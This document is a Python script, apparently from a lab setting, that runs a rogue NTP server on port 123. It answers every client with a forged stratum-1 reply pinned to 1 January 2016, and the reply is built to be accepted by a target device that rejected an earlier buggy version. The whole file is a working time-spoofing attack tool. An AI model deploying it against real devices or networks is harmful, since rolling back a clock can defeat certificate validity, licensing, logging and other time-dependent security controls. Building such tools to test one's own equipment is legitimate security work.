#!/usr/bin/env python3
# ntp_spoof_fixed.py - RFC5905-correct NTP spoof reply builder.
# Fixed version of the earlier spoofer, which wrote timestamps at +4 offsets
# and overflowed the 48-byte buffer into 60-byte replies that the device
# rejects.
#
# Wire format per RFC 5905 (48 bytes):
#   [0]      LI(2) VN(3) Mode(3)
#   [1]      stratum
#   [2]      poll
#   [3]      precision
#   [4:8]    root delay
#   [8:12]   root dispersion
#   [12:16]  reference ID
#   [16:24]  reference timestamp   (ref  @16-24)
#   [24:32]  originate timestamp   (orig @24-32 = EXACT echo of client xmit)
#   [32:40]  receive timestamp     (recv @32-40)
#   [40:48]  transmit timestamp    (xmit @40-48)
import socket
import struct
import time

FIXED_UNIX = 1451606400          # 2016-01-01 00:00:00 UTC
NTP_EPOCH = 2208988800           # seconds 1900 -> 1970
FIXED_NTP = FIXED_UNIX + NTP_EPOCH   # 3660259200
LOG = "/tmp/ntp_spoof_fixed.log"


def wlog(msg):
    try:
        with open(LOG, "a") as f:
            f.write("[%s] %s\n" % (time.strftime("%Y-%m-%d %H:%M:%S"), msg))
    except Exception:
        pass


def build_reply(data):
    """Build a fixed-timestamp 48-byte NTPv4 server reply for a client packet.

    Returns None if data is not a valid mode-3 (client) packet of >= 48 bytes.
    """
    if len(data) < 48:
        return None
    ver = (data[0] >> 3) & 0x7
    mode = data[0] & 0x7
    if mode != 3 or ver < 1:       # only answer client-mode packets
        return None
    originate = bytes(data[40:48])     # client transmit timestamp (exact echo)

    r = bytearray(48)
    r[0] = (0 << 6) | (4 << 3) | 4     # LI=0, VN=4, Mode=4 (server)
    r[1] = 1                           # stratum 1 (primary reference)
    r[2] = data[2]                     # poll (mirror client)
    r[3] = 0xFA                        # precision ~15.6 ms
    r[4:8] = struct.pack(">I", 0)              # root delay
    r[8:12] = struct.pack(">I", 0x00010000)    # root dispersion ~0.015 s
    r[12:16] = b"LAB "                 # reference ID
    r[16:24] = struct.pack(">II", FIXED_NTP, 0)   # ref   @16-24
    r[24:32] = originate                          # orig  @24-32 (echo)
    r[32:40] = struct.pack(">II", FIXED_NTP, 0)   # recv  @32-40
    r[40:48] = struct.pack(">II", FIXED_NTP, 0)   # xmit  @40-48
    return bytes(r)


def main():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(("0.0.0.0", 123))
    wlog("== ntp_spoof_fixed listening on 0.0.0.0:123, serving %s ==" % (
        time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime(FIXED_UNIX))))
    print("ntp_spoof_fixed listening on 0.0.0.0:123 (fixed 2016)", flush=True)
    while True:
        try:
            data, addr = s.recvfrom(512)
            rep = build_reply(data)
            if rep:
                assert len(rep) == 48
                s.sendto(rep, addr)
                wlog("reply to %s:%d (ver/mode=%d/%d, len=%d)" % (
                    addr[0], addr[1], (data[0] >> 3) & 7, data[0] & 7, len(data)))
        except Exception as e:
            wlog("error: %s" % e)


if __name__ == "__main__":
    main()
